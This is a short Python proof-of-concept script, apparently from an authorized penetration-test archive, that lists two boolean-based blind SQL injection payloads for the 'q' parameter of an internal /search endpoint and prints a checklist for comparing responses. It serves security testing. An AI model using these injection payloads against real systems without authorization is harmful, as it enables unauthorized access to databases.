#!/usr/bin/env python3
# CyrilInfo authorized-assessment PoC archive (NOT auto-executed by the app)
# Target: APP-01 /search endpoint · parameter: q · technique: boolean-based blind SQLi
TARGET = "http://10.20.0.12/search?q=1"
PAYLOADS = ["1' AND '1'='1", "1' AND '1'='2"]
print("Authorized lab verification checklist:")
for p in PAYLOADS:
    print(" - compare response for q=" + p)
print("Expected: different response length / status proves injectable parameter.")
